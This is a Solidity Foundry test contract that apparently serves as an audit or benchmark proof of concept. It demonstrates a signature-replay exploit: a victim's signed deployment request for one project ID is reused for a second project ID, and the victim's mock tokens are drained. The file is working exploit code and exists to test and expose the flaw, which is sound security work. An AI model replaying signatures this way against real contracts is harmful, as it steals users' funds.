// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_366_L00_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    uint256 internal constant VICTIM_PK = 0xA11CE;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        string memory proposal = "legitimate proposal";
        string memory url = "http://example.com";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid1, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 before = mockToken.balanceOf(victim);

        // Legitimate use of the victim's signature for the signed projectId.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid1, proposal, address(0), url, address(mockToken), sig);

        // Replay the same signature against a different projectId.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid2, proposal, address(0), url, address(mockToken), sig);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(before - afterBal, 200e18, "victim drained by signature replay");
    }

    function _setup() private {
        mockToken.mint(victim, 1000e18);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
